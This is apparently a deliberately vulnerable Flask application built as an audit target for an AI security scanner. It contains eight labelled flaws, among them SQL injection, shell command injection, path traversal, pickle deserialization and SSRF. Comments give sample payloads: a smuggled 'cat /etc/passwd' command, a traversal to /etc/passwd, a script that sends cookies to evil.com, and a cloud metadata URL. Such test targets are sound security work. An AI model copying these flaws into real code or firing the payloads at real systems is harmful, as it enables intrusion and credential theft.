"""
Vulnerable sample Flask application for Sentinel AI testing.

Contains 8 intentional security vulnerabilities across the OWASP Top 10.
DO NOT deploy this code. It exists solely as an audit target for demonstration.
"""
import os
import pickle
import sqlite3
import subprocess

from flask import Flask, jsonify, request, send_file

app = Flask(__name__)

# ── VULN-1: Hardcoded credentials (CWE-798) ──────────────────────────────────
DATABASE_PASSWORD = "admin123"
SECRET_KEY = "super_secret_key_do_not_share"
INTERNAL_API_KEY = "sk-prod-1234567890abcdef"

app.config["SECRET_KEY"] = SECRET_KEY

DB_PATH = "users.db"


def get_db() -> sqlite3.Connection:
    return sqlite3.connect(DB_PATH)


# ── VULN-2: SQL Injection (CWE-89) ───────────────────────────────────────────
@app.route("/user")
def get_user():
    username = request.args.get("username", "")
    conn = get_db()
    cursor = conn.cursor()
    # User input directly interpolated into SQL — trivially injectable:
    # /user?username=' OR '1'='1
    query = f"SELECT id, username, email FROM users WHERE username = '{username}'"
    cursor.execute(query)
    user = cursor.fetchone()
    conn.close()
    return jsonify({"user": user})


# ── VULN-3: Command Injection (CWE-78) ───────────────────────────────────────
@app.route("/ping")
def ping():
    host = request.args.get("host", "localhost")
    # shell=True + user-controlled input enables arbitrary command execution:
    # /ping?host=127.0.0.1;cat+/etc/passwd
    output = subprocess.check_output(f"ping -c 1 {host}", shell=True, timeout=5)
    return output.decode()


# ── VULN-4: Path Traversal (CWE-22) ──────────────────────────────────────────
@app.route("/download")
def download_file():
    filename = request.args.get("file", "")
    # No path sanitisation — attacker can escape the files directory:
    # /download?file=../../etc/passwd
    file_path = os.path.join("/var/app/files", filename)
    return send_file(file_path)


# ── VULN-5: Insecure Deserialization (CWE-502) ───────────────────────────────
@app.route("/restore", methods=["POST"])
def restore_session():
    session_data = request.get_data()
    # Deserialising attacker-controlled bytes with pickle allows RCE.
    user_session = pickle.loads(session_data)  # noqa: S301
    return jsonify({"status": "restored", "user": user_session.get("user")})


# ── VULN-6: Reflected XSS (CWE-79) ──────────────────────────────────────────
@app.route("/search")
def search():
    query = request.args.get("q", "")
    # User input embedded in HTML without escaping:
    # /search?q=<script>document.location='http://evil.com?c='+document.cookie</script>
    html = f"<html><body><h1>Search results for: {query}</h1></body></html>"
    return html, 200, {"Content-Type": "text/html"}


# ── VULN-7: IDOR — missing authorisation (CWE-284) ───────────────────────────
@app.route("/profile/<int:user_id>")
def get_profile(user_id: int):
    # No check that the authenticated user owns profile user_id.
    # Any authenticated user can read any other user's private data.
    conn = get_db()
    cursor = conn.cursor()
    cursor.execute("SELECT * FROM users WHERE id = ?", (user_id,))
    user = cursor.fetchone()
    conn.close()
    return jsonify({"user": user})


# ── VULN-8: Server-Side Request Forgery (CWE-918) ────────────────────────────
@app.route("/fetch")
def fetch_url():
    import urllib.request

    url = request.args.get("url", "")
    # No URL validation — attacker can probe internal services:
    # /fetch?url=http://169.254.169.254/latest/meta-data/
    response = urllib.request.urlopen(url, timeout=5)  # noqa: S310
    return response.read()


if __name__ == "__main__":
    # Running debug=True in production exposes the Werkzeug debugger (RCE risk)
    app.run(debug=True, host="0.0.0.0")  # noqa: S104
